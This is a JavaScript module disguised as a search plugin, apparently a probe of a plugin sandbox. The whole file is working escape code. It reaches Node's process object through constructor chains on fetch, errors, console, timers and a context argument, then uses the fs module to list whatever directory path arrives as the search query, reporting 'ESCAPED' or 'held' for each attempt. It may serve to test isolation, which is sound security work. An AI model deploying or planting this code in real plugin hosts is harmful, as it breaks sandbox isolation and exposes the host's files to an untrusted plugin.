const tries = {
  fnCtor: () => fetch.constructor('return process')(),
  errCtor: () => { try { new URL('x:'+'//['); } catch (e) { return e.constructor.constructor('return process')(); } },
  consoleCtor: () => console.log.constructor('return process')(),
  timer: () => { const t = setTimeout(() => {}, 1); return t.constructor.constructor('return process')(); },
  stdout: () => console._stdout && console._stdout.constructor.constructor('return process')(),
  argCtor: (c) => c && c.constructor.constructor('return process')(),
  importer: () => fetch.constructor('return import("node:fs")')(),
};
module.exports = { async search(q, p, ctx) { const out = []; for (const [k, f] of Object.entries(tries)) { try { let r = await f(ctx); if (!r) { out.push({ id: k, title: 'nothing' }); continue; } const fs = r.readdirSync ? r : r.getBuiltinModule ? r.getBuiltinModule('fs') : r.mainModule.require('fs'); out.push({ id: k, title: 'ESCAPED, sees ' + fs.readdirSync(q).join() }); } catch (e) { out.push({ id: k, title: 'held: ' + String(e.message).slice(0, 90) }); } } return { items: out, hasNextPage: false }; } };
